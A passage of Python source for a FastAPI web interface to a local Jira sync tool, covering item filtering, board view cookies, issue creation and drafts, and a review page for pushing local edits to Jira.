    app = FastAPI(title="Jira Workbench API")

    @app.middleware("http")
    async def _serialize_cache_mutations(request: Request, call_next: Any) -> Any:
        # A refresh can move/rebuild an issue directory. Serialize POSTs
        # before their first read so a submitted edit uses the refreshed
        # location and cannot be overwritten by the refresh's shadow copy.
        if request.method != "POST":
            return await call_next(request)
        from .sync import SyncLockBusy, sync_lock

        status_save = re.fullmatch(r"/items/[^/]+/status", request.url.path) is not None
        deadline = monotonic() + STATUS_SYNC_WAIT_SECONDS
        while True:
            guard = sync_lock(jira_dir, blocking=False)
            try:
                guard.__enter__()
                break
            except SyncLockBusy:
                if status_save and monotonic() >= deadline:
                    return await _status_sync_retry_page(request)
                # Do not occupy a worker while waiting: many queued edits
                # must not exhaust the pool needed by the lock holder.
                await asyncio.sleep(.05)
        try:
            return await call_next(request)
        finally:
            guard.__exit__(None, None, None)

    # serve --watch (watch.BackgroundSync): any real request counts as UI
    # activity and wakes an idle-paused syncer; the status chip's own poll
    # must not, or an open-but-unused tab would keep it syncing forever.
    if background_sync is not None:

        @app.middleware("http")
        async def _record_ui_activity(request: Any, call_next: Any) -> Any:
            if request.url.path != "/api/sync/status":
                background_sync.touch()
            _sync_status_enabled.set(True)
            return await call_next(request)

    @app.get("/api/sync/status")
    def get_sync_status() -> dict[str, Any]:
        if background_sync is None:
            return {"enabled": False}
        return background_sync.status()

    # Same lifetime/intent as the TUI's own app.issue_type_fields_cache
    # (tui/app.py): one issue_createmeta call per project for as long as
    # this process runs, not one per request. The New Issue page's Type
    # field auto-submits the whole form on every change to reveal that
    # type's own fields -- without this, each of those reloads (and the
    # final POST) re-fetched the full create-metadata live from Jira,
    # which is what made picking a Type feel sluggish.
    type_fields_cache: dict[str, dict[str, dict[str, object]]] = {}

    def cached_type_fields(project: str, client: Any) -> dict[str, dict[str, object]]:
        if project not in type_fields_cache:
            type_fields_cache[project] = fetch_issue_types(client, project)
        return {name: item["fields"] for name, item in type_fields_cache[project].items()}

    def child_type_fields(project: str, client: Any, parent_key: str) -> dict[str, dict[str, object]] | None:
        if not parent_key:
            return None
        try:
            parent_issue = load_issue(jira_dir, parent_key)
        except ViewError as exc:
            raise IssueError(str(exc)) from exc
        parent_type = as_dict(as_dict(parent_issue.get("fields")).get("issuetype"))
        level = issue_hierarchy_level(parent_issue)
        if parent_type.get("subtask") or (level is not None and level < 0):
            raise IssueError("Subtasks cannot have children")
        if level != 0:
            return None
        cached_type_fields(project, client)
        types = {
            name: item["fields"] for name, item in type_fields_cache[project].items()
            if item.get("subtask") is True
        }
        if not types:
            raise IssueError("No creatable subtask types are available for this parent")
        return types

    # Same idea, for the Agile "Rank" custom field's id -- instance-wide
    # (not per-project), and the board-position route needs it on every
    # drag-drop that reorders anything, so this avoids a live
    # fetch_all_field_names() round trip per drag. "unfetched" (not None)
    # is the not-yet-cached sentinel, since None is itself a valid, real
    # result (no Rank field on this instance).
    _rank_field_id_state: dict[str, str | None] = {}

    def cached_rank_field_id(client: Any) -> str | None:
        if "value" not in _rank_field_id_state:
            _rank_field_id_state["value"] = fetch_rank_field_id(client)
        return _rank_field_id_state["value"]

    # In-memory only, keyed by a locally-minted id (never the engine's own
    # session/thread id -- see the "Show live progress on the Assistant
    # page" plan). A completed conversation's settled fields (engine/
    # turns/engine_session_id) are persisted to assistant_conversations.json
    # (see _save_assistant_conversations) and reloaded here on startup, so
    # a server restart no longer silently drops history -- only a turn
    # that was still "running" at the moment of a restart is lost (its
    # subprocess is gone regardless of what jira-wb does).
    #
    # Each entry: {"engine": str, "status": "running"|"done", "steps":
    # [str, ...] (this turn's steps so far), "turns": [{"question":...,
    # "answer":...}, ...] (completed turns, including this one once
    # status=="done"), "engine_session_id": str | None (for the *next*
    # turn's --resume), "error": str | None}. Mutated from both a
    # request-handling thread and the background threads post_assistant
    # starts: inserting a conversation and saving the history (which
    # iterates the dict) both hold _assistant_conversations_lock, so a save
    # never sees the dict change size mid-iteration and two finishing turns
    # never interleave their writes. Per-entry updates (key assignment,
    # list.append) stay unguarded -- atomic enough under the GIL.
    _assistant_conversations: dict[str, dict[str, Any]] = _load_assistant_conversations(jira_dir)
    _assistant_conversations_lock = threading.Lock()

    @app.get("/api/items")
    def list_items(
        project: list[str] | None = Query(None),
        status: list[str] | None = Query(None),
        component: list[str] | None = Query(None),
        fixVersion: list[str] | None = Query(None),  # noqa: N803 -- matches filter_items' own field_filters key
        assignee: list[str] | None = Query(None),
        pattern: str | None = None,
        active: bool = True,
        board: str | None = None,
        board_scope: str | None = None,
    ) -> dict[str, Any]:
        field_filters = {
            key: values
            for key, values in (
                ("project", [v for v in (project or []) if v]),
                ("status", [v for v in (status or []) if v]),
                ("component", [v for v in (component or []) if v]),
                ("fixVersion", [v for v in (fixVersion or []) if v]),
                ("assignee", [v for v in (assignee or []) if v]),
            )
            if values
        }
        try:
            return items_data(
                jira_dir,
                config,
                field_filters=field_filters,
                pattern=pattern,
                active=active,
                board=board,
                board_scope=board_scope,
            )
        except ViewError as exc:
            raise HTTPException(status_code=404, detail=str(exc)) from exc

    @app.get("/api/items/{key}")
    def get_item(key: str) -> dict[str, Any]:
        try:
            # Freshdesk tickets are listed by /api/items too; fall back as the HTML detail page does.
            detail = item_detail_data(jira_dir, key) or freshdesk_ticket_detail_data(jira_dir, key)
        except MetadataError as exc:
            raise HTTPException(status_code=500, detail=str(exc)) from exc
        if detail is None:
            raise HTTPException(status_code=404, detail=f"work item {key} is not synced locally")
        return detail

    @app.get("/api/meta/versions")
    def get_versions(project: str | None = None) -> dict[str, Any]:
        try:
            return {"versions": meta_versions_data(jira_dir, config, project)}
        except MetadataError as exc:
            raise HTTPException(status_code=404, detail=str(exc)) from exc

    @app.get("/api/meta/components")
    def get_components(project: str | None = None, component_field: str | None = None) -> dict[str, Any]:
        try:
            return {"components": meta_components_data(jira_dir, config, project, component_field)}
        except MetadataError as exc:
            raise HTTPException(status_code=404, detail=str(exc)) from exc

    @app.get("/api/meta/boards")
    def get_boards(project: str | None = None, component_field: str | None = None) -> dict[str, Any]:
        try:
            return {"boards": meta_boards_data(jira_dir, config, project, component_field)}
        except MetadataError as exc:
            raise HTTPException(status_code=404, detail=str(exc)) from exc

    @app.get("/", response_class=HTMLResponse)
    def items_page(
        request: Request,
        response: Response,
        project: list[str] | None = Query(None),
        status: list[str] | None = Query(None),
        component: list[str] | None = Query(None),
        fixVersion: list[str] | None = Query(None),  # noqa: N803
        assignee: list[str] | None = Query(None),
        pattern: str | None = None,
        active: str | None = None,
        board: str | None = None,
        board_scope: str | None = None,
        swimlane: str | None = None,
        show_released: str | None = None,
        show_archived: str | None = None,
        sort: str | None = None,
        dir: str | None = None,  # noqa: A002 -- matches the query param name
        flash: str | None = None,
        flash_kind: str | None = None,
        flash_href: str | None = None,
    ) -> str:
        view_cookie = _load_view_cookie(request)
        current_board = view_cookie["current_board"]
        per_board = view_cookie["per_board"]

        def _apply_remembered(fields: dict[str, Any], *, keep_board: str | None) -> None:
            nonlocal project, status, component, fixVersion, assignee, pattern
            nonlocal active, board, board_scope, swimlane, show_released, show_archived, sort, dir
            project = fields["project"]
            status = fields["status"]
            component = fields["component"]
            fixVersion = fields["fixVersion"]
            assignee = fields["assignee"]
            pattern = fields["pattern"]
            active = fields["active"]
            board_scope = fields["board_scope"]
            swimlane = fields["swimlane"]
            show_released = fields["show_released"]
            show_archived = fields["show_archived"]
            sort = fields["sort"]
            dir = fields["dir"]
            if keep_board is not None:
                board = keep_board

        # A bare "/" (no query string at all -- a fresh nav click, not a
        # filter-form submission) restores whichever board was last active
        # and that board's own remembered filters, so a plain reload
        # doesn't snap back to the config.toml default the moment you've
        # changed a filter/sort/swimlane. config.toml's saved [view]
        # defaults -- also what every other interface (CLI/TUI) reads --
        # only apply on a genuinely first-ever visit (no cookie at all yet).
        if not request.query_params:
            remembered_qs = per_board.get(current_board or "") if current_board is not None else None
            if remembered_qs is not None:
                _apply_remembered(_fields_from_query_string(remembered_qs), keep_board=current_board)
            else:
                project = list(config.view_project or ())
                status = list(config.view_status or ())
                component = list(config.view_component or ())
                fixVersion = list(config.view_fix_version or ())
                assignee = list(config.view_assignee or ())
                pattern = config.view_filter
                active = "1" if config.view_active is None or config.view_active else "0"
                board = config.view_board
                board_scope = config.view_board_scope
                swimlane = config.view_swimlane
        # Once any filter param is present the request is explicit and
        # wins outright, including an intentionally-cleared (empty) field
        # -- *except* when the board itself just changed (only detected
        # when this request actually names a board, however blank -- a
        # partial/synthetic request that omits "board" entirely has
        # nothing to compare, so it's left alone): the other fields it
        # carries belong to whatever board was previously selected, not
        # this new one, so they're discarded in favor of this board's own
        # last-remembered state (or a clean slate, if this board has never
        # been visited before) rather than bleeding across boards.
        elif board is not None and current_board is not None and board != current_board:
            remembered_qs = per_board.get(board)
            if remembered_qs is not None:
                _apply_remembered(_fields_from_query_string(remembered_qs), keep_board=board)
            else:
                new_board = board
                project = status = component = fixVersion = assignee = []
                pattern = None
                # The synthetic "Modified Items" board exists to review
                # locally staged edits before pushing -- Active-only
                # defaulting on (like every real board) would silently
                # hide exactly the modifications most worth reviewing
                # (e.g. a status change to Done/Closed is itself the
                # pending edit), leaving "0 of N synced items match" with
                # no clue that the real cause is the Active-only filter,
                # not an absence of modified items.
                active = "0" if new_board == MODIFIED_BOARD_NAME else "1"
                board_scope = None
                swimlane = None
                show_released = None
                show_archived = None
                sort = None
                dir = "desc"
                board = new_board

        field_filters = {
            key: values
            for key, values in (
                ("project", [v for v in (project or []) if v]),
                ("status", [v for v in (status or []) if v]),
                ("component", [v for v in (component or []) if v]),
                ("fixVersion", [v for v in (fixVersion or []) if v]),
                ("assignee", [v for v in (assignee or []) if v]),
            )
            if values
        }
        active_only = active == "1"
        # A Freshdesk-only setup (no Jira project ever synced, so no
        # manifest.json) is a real, if unusual, starting point -- only bail
        # out here if there's neither a Jira manifest nor any configured
        # Freshdesk source to show instead.
        if not (jira_dir / "manifest.json").exists() and not config.freshdesk_sources:
            return page("<h1>Jira Workbench</h1><p>No manifest found. Run <code>jira-wb sync</code>.</p>")
        # Per project: the index and the items it yields span every project.
        component_fields = config.component_fields_by_project()
        from .db import count_items, reindex_items

        if count_items(jira_dir) == 0:
            # index.db exists (bootstrapped) but has never actually been
            # reindexed -- e.g. a fresh index.db created by opening it
            # once, with no `jira-wb sync`/`db reindex` run since. Every
            # SQL-only helper below (filtered_manifest_items, field_counts,
            # count_items itself) trusts the index completely with no
            # per-item file fallback (unlike load_manifest_items), so left
            # unchecked this would silently render "0 of 0" instead of the
            # real, already-synced data manifest.json says exists.
            # Self-heals here instead: one slow request rebuilds it, every
            # request after this one hits the normal fast path.
            reindex_items(jira_dir, component_fields)
        # filtered_manifest_items pushes the SQL-native fields (not
        # fixVersion -- see its own docstring) plus board membership down
        # into a WHERE clause as a safe-superset narrowing (db.list_items);
        # filter_items below still runs the exact same, unchanged filtering
        # it always has, just over a much smaller candidate set instead of
        # every synced item.
        sql_field_filters = {
            field: values
            for field, values in field_filters.items()
            if field in {"project", "status", "component", "assignee"}
        }
        show_archived_only = show_archived == "1"

        def _archived_by_project(
            candidate_items: list[dict[str, Any]],
        ) -> tuple[dict[str, set[str]], dict[str, set[str]]]:
            # Built from whichever projects are actually present in the
            # (already SQL-narrowed) candidate set, not every synced
            # project -- same project-scoping discipline as the fix-version
            # checklist's own per-project version lookups.
            projects = {str(item.get("project") or "") for item in candidate_items}
            projects.discard("")
            return (
                {project_name: archived_version_names(jira_dir, project_name) for project_name in projects},
                {project_name: archived_component_names(jira_dir, project_name) for project_name in projects},
            )

        if board == MODIFIED_BOARD_NAME:
            # Not a real board -- bypasses matches_board entirely in favor
            # of filter_items' own modified_only/modified_keys, which
            # nothing in this app's web GUI used until now -- and isn't a
            # board list_items' json_each check could match against either.
            # Active-only and archived-exclusion are bypassed outright here
            # too (active=False, show_archived=True), not just left at
            # whatever the checkboxes say -- this board exists specifically
            # to review every pending local edit before pushing, and a
            # modified item can easily also be Done/Closed (that's often
            # the edit itself) or tagged with an archived fix
            # version/component for entirely unrelated reasons; either one
            # silently hiding it from its own review board would defeat
            # the board's whole purpose.
            # Freshdesk items never carry a shadow (no edit pipeline exists
            # for them yet), so modified_only naturally excludes them below
            # without needing to skip merging them in here.
            narrowed = filtered_manifest_items(jira_dir, component_fields, field_filters=sql_field_filters)
            narrowed += _freshdesk_indexed_items(jira_dir, config)
            archived_names, archived_component_names_by_project = _archived_by_project(narrowed)
            filtered = filter_items(
                narrowed,
                field_filters=field_filters,
                pattern=pattern,
                active=False,
                modified_only=True,
                modified_keys=modified_issue_keys(jira_dir),
                show_archived=True,
                archived_names_by_project=archived_names,
                archived_component_names_by_project=archived_component_names_by_project,
            )
        else:
            narrowed = filtered_manifest_items(
                jira_dir, component_fields, field_filters=sql_field_filters, board=board or None
            )
            # An explicit board filters Freshdesk items out on their own
            # (they always have an empty boards list, see
            # _freshdesk_indexed_items' own docstring) -- merged in
            # unconditionally rather than only when no board is selected.
            narrowed += _freshdesk_indexed_items(jira_dir, config)
            archived_names, archived_component_names_by_project = _archived_by_project(narrowed)
            filtered = filter_items(
                narrowed,
                field_filters=field_filters,
                pattern=pattern,
                active=active_only,
                board=board or None,
                board_scope=board_scope or None,
                show_archived=show_archived_only,
                archived_names_by_project=archived_names,
                archived_component_names_by_project=archived_component_names_by_project,
            )
        show_released_only = show_released == "1"
        query: dict[str, Any] = {
            "project": project or [],
            "status": status or [],
            "component": component or [],
            "fixVersion": fixVersion or [],
            "assignee": assignee or [],
            "pattern": pattern or "",
            "active": "1" if active_only else "0",
            "board": board or "",
            "board_scope": board_scope or "",
            "swimlane": normalize_swimlane(swimlane),
            "show_released": "1" if show_released_only else "",
            "show_archived": "1" if show_archived_only else "",
            "sort": sort or "",
            "dir": dir or "desc",
        }
        board_key = query["board"]
        per_board[board_key] = urlencode({k: v for k, v in query.items() if k != "board"}, doseq=True)
        cookie_payload = json.dumps({"current_board": board_key, "per_board": per_board})
        response.set_cookie(LAST_VIEW_COOKIE, cookie_payload, max_age=60 * 60 * 24 * 365, httponly=True, samesite="lax")
        boards = [
            MODIFIED_BOARD_NAME,
            *sorted(
                {
                    str(b.get("name"))
                    for b in load_cached_boards(jira_dir)
                    if b.get("name") and b.get("active", True)
                }
            ),
        ]
        # Real versions cache, not just what happens to be assigned on
        # currently-synced items -- same source of truth the TUI's own
        # version picker reads from, so "unreleased/archived" means the
        # same thing in both places.
        selected_projects = [value for value in (project or []) if value]
        if selected_projects:
            allowed_version_names = {
                name
                for selected_project in selected_projects
                for name in version_options(jira_dir, project=selected_project, include_released=show_released_only)
            }
        else:
            allowed_version_names = set(version_options(jira_dir, include_released=show_released_only))
        allowed_version_names = {name.strip().lower() for name in allowed_version_names}
        return render_items_page(
            filtered,
            count_items(jira_dir) + len(_freshdesk_indexed_items(jira_dir, config)),
            query,
            boards,
            allowed_version_names,
            jira_dir,
            config,
            flash=flash,
            flash_kind=flash_kind,
            flash_href=flash_href,
        )

    @app.get("/goto")
    def goto_item(goto_key: str = "") -> RedirectResponse:
        # The sidebar's own quick-jump box (every page) -- deliberately a
        # real navigation (redirect to /items/{KEY}), not a filter change,
        # since the whole point is reaching an issue even when it doesn't
        # match whatever's currently filtered/shown.
        normalized = goto_key.strip().upper()
        if not normalized:
            return RedirectResponse(url="/", status_code=303)
        if not ISSUE_KEY_PATTERN.match(normalized):
            query_string = urlencode(
                {"flash": f"'{goto_key.strip()}' doesn't look like a Jira issue key (e.g. PROJ-123)", "flash_kind": "error"}
            )
            return RedirectResponse(url=f"/?{query_string}", status_code=303)
        if item_detail_data(jira_dir, normalized) is None:
            query_string = urlencode({"flash": f"{normalized} is not synced locally", "flash_kind": "error"})
            return RedirectResponse(url=f"/?{query_string}", status_code=303)
        return RedirectResponse(url=f"/items/{normalized}", status_code=303)

    @app.post("/save-filter")
    def save_filter(
        project: list[str] = Form([]),
        status: list[str] = Form([]),
        component: list[str] = Form([]),
        fixVersion: list[str] = Form([]),  # noqa: N803
        assignee: list[str] = Form([]),
        pattern: str = Form(""),
        active: str = Form("0"),
        board: str = Form(""),
        board_scope: str = Form(""),
        swimlane: str = Form(""),
        show_released: str = Form(""),
        show_archived: str = Form(""),
        sort: str = Form(""),
        dir: str = Form("desc"),  # noqa: A002 -- matches the form field name
    ) -> RedirectResponse:
        if config_path is None:
            raise HTTPException(status_code=400, detail="no config file location known")
        normalized_swimlane = normalize_swimlane(swimlane)
        try:
            save_view_defaults(
                config_path,
                {
                    "project": project,
                    "status": status,
                    "component": component,
                    "fix_version": fixVersion,
                    "assignee": assignee,
                    "filter": pattern or None,
                    "active": active == "1",
                    "board": board or None,
                    "board_scope": board_scope or None,
                    # "none" is swimlane's own default (same effect as the
                    # key being absent at all), so it's not worth persisting
                    # explicitly -- matches board/board_scope's own None-
                    # clears-the-key convention above.
                    "swimlane": normalized_swimlane if normalized_swimlane != "none" else None,
                    # show_released/show_archived are deliberately not
                    # saved -- like the TUI's own version-picker toggle,
                    # they're a transient per-view reveal, not a persisted
                    # default.
                },
            )
        except ConfigError as exc:
            raise HTTPException(status_code=400, detail=str(exc)) from exc
        query_string = urlencode(
            {
                "project": project,
                "status": status,
                "component": component,
                "fixVersion": fixVersion,
                "assignee": assignee,
                "pattern": pattern,
                "active": active,
                "board": board,
                "board_scope": board_scope,
                "swimlane": normalized_swimlane,
                "show_released": show_released,
                "show_archived": show_archived,
                "sort": sort,
                "dir": dir,
            },
            doseq=True,
        )
        return RedirectResponse(url=f"/?{query_string}", status_code=303)

    # Registered before "/items/{key}" -- Starlette matches routes in
    # registration order, so "/items/new" would otherwise be swallowed by
    # the "{key}" path parameter (matching key="new") before ever reaching
    # this route.
    @app.get("/items/new", response_class=HTMLResponse)
    def new_issue_page(
        project: str | None = None,
        type: str | None = Query(None),  # noqa: A002
        summary: str | None = None,
        description: str | None = None,
        component: str | None = None,
        version: str | None = None,
        priority: str | None = None,
        labels: list[str] = Query([]),  # noqa: B008
        assignee: str | None = None,
        reporter: str | None = None,
        parent: str | None = None,
        epic: str | None = None,
        return_to: str | None = None,
        board: str | None = None,
        target_scope: str | None = None,
        flash: str | None = None,
        flash_kind: str | None = None,
    ) -> str:
        fresh_form = not type
        resolved_project = project or config.default_project_key()
        if not resolved_project:
            raise HTTPException(status_code=400, detail="no project configured -- pass ?project=KEY")
        if is_project_read_only(jira_dir, resolved_project):
            return render_issue_create_unavailable_page(resolved_project, f"project {resolved_project} is read-only")
        try:
            _, client = api_client_from_config(
                resolved_project, config.jira_url, config.jira_email, config.jira_api_token
            )
            type_fields = cached_type_fields(resolved_project, client)
            child_types = child_type_fields(resolved_project, client, epic or "")
            if child_types is not None:
                type_fields = child_types
                if type not in type_fields:
                    type = next(iter(type_fields)) if len(type_fields) == 1 else None
        except (MetadataError, IssueError) as exc:
            return render_issue_create_unavailable_page(resolved_project, str(exc))
        if not type_fields:
            return render_issue_create_unavailable_page(
                resolved_project, f"no creatable issue types found for project {resolved_project}"
            )
        component_field = config.effective_component_field(resolved_project) or "components"

        query: dict[str, Any] = {
            "project": resolved_project,
            "type": type or "",
            "summary": summary or "",
            "description": description or "",
            "component": component or "",
            "version": version or "",
            "priority": priority or "",
            "labels": ",".join(v for v in labels if v.strip()),
            "assignee": assignee or "",
            "reporter": reporter or "",
            "parent": parent or epic or "",
            "epic": epic or "",
            "return_to": return_to or "",
            "board": board or "",
            "target_scope": target_scope or "",
        }
        # Epic-based defaults (mirrors IssueCreateScreen's epic_item
        # prefill) -- only applied to a fresh, untouched form (no type
        # chosen yet), so reloading after picking a Type never clobbers
        # values the user may have already edited.
        if epic and fresh_form:
            epic_item = next((item for item in all_items(jira_dir, config) if item.get("key") == epic), None)
            if epic_item:
                query["component"] = query["component"] or str(epic_item.get("component") or "")
                query["version"] = query["version"] or str(epic_item.get("fixVersion") or "")
                query["priority"] = query["priority"] or str(epic_item.get("priority") or "")
                query["assignee"] = query["assignee"] or str(epic_item.get("assignee") or "")
                query["parent"] = query["parent"] or epic

        query["fixed_type"] = child_types is not None and len(type_fields) == 1
        default_reporter = ""
        if any("reporter" in fields for fields in type_fields.values()):
            try:
                current_user = fetch_current_user(client)
                default_reporter = str(current_user.get("displayName") or current_user.get("emailAddress") or "")
            except IssueError:
                default_reporter = ""

        return render_issue_create_page(
            jira_dir,
            config,
            resolved_project,
            type_fields,
            component_field,
            query,
            default_reporter,
            flash=flash,
            flash_kind=flash_kind,
        )

    @app.post("/items/new", dependencies=[Depends(_require_same_origin)])
    def post_new_issue(
        project: str = Form(...),
        type: str = Form(""),  # noqa: A002
        summary: str = Form(""),
        description: str = Form(""),
        component: str = Form(""),
        version: str = Form(""),
        priority: str = Form(""),
        labels: str = Form(""),
        assignee: str = Form(""),
        reporter: str = Form(""),
        parent: str = Form(""),
        epic: str = Form(""),
        return_to: str = Form(""),
        board: str = Form(""),
        target_scope: str = Form(""),
        action: str = Form(""),
    ) -> RedirectResponse:
        def back_to_form(message: str) -> RedirectResponse:
            params = {
                "project": project,
                "type": type,
                "summary": summary,
                "description": description,
                "component": component,
                "version": version,
                "priority": priority,
                "labels": labels,
                "assignee": assignee,
                "reporter": reporter,
                "parent": parent,
                "epic": epic,
                "return_to": return_to,
                "board": board,
                "target_scope": target_scope,
                "flash": message,
                "flash_kind": "error",
            }
            query_string = urlencode({k: v for k, v in params.items() if v}, doseq=True)
            return RedirectResponse(url=f"/items/new?{query_string}", status_code=303)

        if not type:
            return back_to_form("Issue type is required")
        if not summary.strip():
            return back_to_form("Summary is required")
        if not description.strip():
            return back_to_form("Description is required")
        if is_project_read_only(jira_dir, project):
            return back_to_form(f"project {project} is read-only")

        component_field = config.effective_component_field(project) or "components"
        component_value = _strip_sentinel(component, "(none)")
        version_value = _strip_sentinel(version, "(none)")
        priority_value = _strip_sentinel(priority, "(none)")
        parent_value = _strip_sentinel(parent, "(none)")
        assignee_value = _strip_sentinel(assignee, "(unassigned)")
        label_values = comma_parts(labels)

        if epic:
            try:
                _, validation_client = api_client_from_config(
                    project, config.jira_url, config.jira_email, config.jira_api_token
                )
                child_types = child_type_fields(project, validation_client, epic)
                if child_types is not None:
                    if type not in child_types:
                        return back_to_form("A child of this parent must use a subtask issue type")
                    if not parent_value:
                        return back_to_form("A subtask requires a parent")
                    if child_type_fields(project, validation_client, parent_value) is None:
                        return back_to_form("A subtask requires a standard issue as its parent")
            except (MetadataError, IssueError) as exc:
                return back_to_form(str(exc))

        if action == "draft":
            # Staged locally only: no Jira call here at all. Whether the
            # type accepts each field is checked against Jira's create
            # metadata when the draft is pushed (or push-validated).
            placement = None
            if board and target_scope:
                entry = _find_board_entry(jira_dir, project, board)
                if entry is None or entry.get("id") is None or target_scope not in {"active", "backlog"}:
                    return back_to_form("Cannot save requested board placement; reload the board and try again")
                placement = {"boardId": entry["id"], "scope": target_scope}
            try:
                draft = create_draft(
                    jira_dir,
                    project=project,
                    fields={
                        "type": type,
                        "summary": summary,
                        "description": description,
                        "component": component_value,
                        "fixVersion": version_value,
                        "priority": priority_value,
                        "parent": parent_value,
                        "labels": label_values,
                        "assignee": assignee_value,
                    },
                    component_field=component_field,
                    placement=placement,
                )
            except ShadowError as exc:
                return back_to_form(str(exc))
            params = {
                "flash": f"{draft['key']} saved as a draft; it is not in Jira until pushed",
                "flash_kind": "success",
                "return_to": return_to or "/",
            }
            return RedirectResponse(url=f"/items/push-review?{urlencode(params)}", status_code=303)

        try:
            _, client = api_client_from_config(project, config.jira_url, config.jira_email, config.jira_api_token)
            type_fields = cached_type_fields(project, client)
            create_fields = type_fields.get(type, {})
        except (MetadataError, IssueError) as exc:
            return back_to_form(str(exc))

        # Client-side (HTML5 required + jiraWbValidateRequired) already
        # steers the user away from this, but it's just a UX nicety, not a
        # security boundary -- Jira's own createmeta is the authority on
        # what's actually required per issue type, checked here too so a
        # crafted/stale request can't slip a genuinely required field
        # through blank and hit create_issue's much less friendly error.
        for jira_key, submitted_value, label in (
            (component_field, component_value, "Component"),
            ("fixVersions", version_value, "Fix version"),
            ("priority", priority_value, "Priority"),
            ("assignee", assignee_value, "Assignee"),
            ("reporter", reporter.strip(), "Reporter"),
        ):
            if _issue_create_field_required(create_fields, jira_key) and not submitted_value:
                return back_to_form(f"{label} is required")

        try:
            fields = build_create_fields(
                project=project,
                issue_type=type,
                summary=summary.strip(),
                description=description.strip(),
                component_field=component_field,
                component=component_value or None,
                parent=parent_value or None,
                priority=priority_value or None,
                fix_version=version_value or None,
                labels=label_values or None,
                assignee=user_payload(jira_dir, assignee_value, project=project) if assignee_value else None,
                create_fields=create_fields,
                # The form defaults the reporter to the current user's
                # display name; resolve that to their real accountId even
                # when they never appear on a synced issue.
                reporter=(current_user_payload(client, reporter) or user_payload(jira_dir, reporter, project=project))
                if reporter.strip()
                else None,
            )
            key = create_issue(client, fields)
        except (MetadataError, IssueError, ShadowError) as exc:
            return back_to_form(str(exc))

        try:
            refresh_local_issue_after_push(
                jira_dir, key, client, component_field, index_component_fields=config.component_fields_by_project()
            )
        except ShadowError as exc:
            query_string = urlencode({"flash": f"created but local refresh failed: {exc}", "flash_kind": "error"})
            return RedirectResponse(url=f"/items/{key}?{query_string}", status_code=303)

        # A plain issue_create doesn't control which section (Backlog vs
        # the board) a new issue lands in -- Jira decides that on its own,
        # which is exactly the "why did it land on the active board"
        # confusion this feature exists to fix. When the "+" was clicked
        # from a specific section, explicitly move the new issue there
        # right away, then refresh this project's whole board cache (not
        # just this one key) so the Items list reflects it immediately
        # rather than waiting for the next manual `meta refresh --boards`.
        # The issue itself is already created either way -- a failed move
        # here is surfaced as a warning below, not treated as the create
        # itself having failed.
        scope_move_error: str | None = None
        if board and target_scope:
            board_entry = _find_board_entry(jira_dir, project, board)
            if board_entry is None:
                scope_move_error = f"created, but board {board!r} was not found to move it into {target_scope}"
            else:
                board_id = board_entry.get("id")
                try:
                    if target_scope == "backlog":
                        move_issue_to_backlog(client, board_id, key)
                    elif board_id is not None:
                        move_issue_to_board(client, board_id, key)
                    refresh_boards_api(jira_dir, project, client, component_field)
                except Exception as exc:  # noqa: BLE001 -- surfaced as a warning, not raised
                    scope_move_error = f"created, but moving it to {target_scope} failed: {exc}"

        # Land back on the list you opened "New issue" from, not the new
        # issue's own Detail page -- but a filter that doesn't happen to
        # match what you just created (wrong project/status/component
        # selected, etc.) would otherwise make it look like creation
        # silently failed, so that case (and a failed scope_move above)
        # gets a clickable warning banner pointing at the issue instead of
        # a plain success message.
        # return_to is request-supplied; only a local path may become the redirect target.
        return_to = _local_href(return_to) or ""
        if scope_move_error:
            params = {"flash": f"{key} {scope_move_error}", "flash_kind": "warning", "flash_href": f"/items/{key}"}
        elif return_to and not _list_url_matches_item(jira_dir, config, return_to, key):
            params = {
                "flash": f"{key} created, but it doesn't match your current filters",
                "flash_kind": "warning",
                "flash_href": f"/items/{key}",
            }
        else:
            params = {"flash": f"{key} created", "flash_kind": "success"}

        if return_to:
            separator = "&" if "?" in return_to else "?"
            return RedirectResponse(url=f"{return_to}{separator}{urlencode(params)}", status_code=303)
        return RedirectResponse(url=f"/items/{key}?{urlencode(params)}", status_code=303)

    # Registered before "/items/{key}" -- Starlette matches routes in
    # registration order, so "/items/push-review" would otherwise be
    # swallowed by the "{key}" path parameter (matching key="push-review")
    # before ever reaching this route, same reason "/items/new" is too.
    @app.get("/items/push-review", response_class=HTMLResponse)
    def push_review_page(
        return_to: str | None = None, flash: str | None = None, flash_kind: str | None = None
    ) -> str:
        # The Items list's "Review & push N modified" link lands here
        # first -- every locally modified issue's own diff, reviewed
        # before the actual push happens on this page's own confirm.
        # _human_friendly_diff_html (not shadow.py's render_diff, which
        # stays as-is for the Detail page's "Local diff" and the CLI) --
        # a unified diff of pretty-printed JSON is right for a terminal,
        # not a browser reader looking at a one-word field change.
        # The "Back to items" link renders this request-supplied URL as an
        # href, so it gets the same local-path check as flash links.
        return_to_value = _local_href(return_to) or "/"
        keys = sorted(modified_issue_keys(jira_dir))
        sections = []
        for key in keys:
            # The key alone ("SAT-142") doesn't say what the issue is
            # about -- the summary is what actually lets you recognize it
            # at a glance in a list of several.
            detail = item_detail_data(jira_dir, key)
            summary_text = (
                str(as_dict(detail["issue"].get("fields")).get("summary") or "") if detail is not None else ""
            )
            label = f"{key} — {summary_text}" if summary_text else key
            diff_html = _human_friendly_diff_html(jira_dir, config, key)
            sections.append(f'<details class="local-diff" open><summary>{html.escape(label)}</summary>{diff_html}</details>')
        draft_keys = all_draft_keys(jira_dir)
        for key in draft_keys:
            draft = load_draft(jira_dir, key)
            if draft is not None:
                sections.append(_draft_review_html(draft, return_to_value))
        corrections = pending_description_corrections(jira_dir)
        for correction in corrections:
            sections.append(_description_correction_review_html(correction))
        total = len(set(keys) | set(draft_keys) | {entry["key"] for entry in corrections})
        push_form = ""
        if total:
            push_form = f"""
            <form method="post" action="/items/push-all"
              onsubmit="return confirm('Push {total} item(s) to Jira now? Drafts are created as new issues.') && jiraWbPending(this, 'Pushing {total} item(s)…')">
              <input type="hidden" name="return_to" value="{html.escape(return_to_value)}">
              <button type="submit" class="btn btn-primary">Push {total} to Jira</button>
            </form>
            """
        flash_html = ""
        if flash:
            flash_html = f'<p class="flash flash-{html.escape(flash_kind or "success")}">{html.escape(flash)}</p>'
        draft_note = (
            f" {len(draft_keys)} draft(s) will be created as new issues, parents before children."
            if draft_keys
            else ""
        )
        correction_note = (
            f" {len(corrections)} pending description correction(s) will be retried."
            if corrections else ""
        )
        body = f"""
        <header>
          <p><a href="{html.escape(return_to_value)}">Back to items</a></p>
          <h1>Review changes before pushing</h1>
          <p>{len(keys)} locally modified issue(s) will be pushed to Jira.{draft_note}{correction_note}</p>
          {flash_html}
        </header>
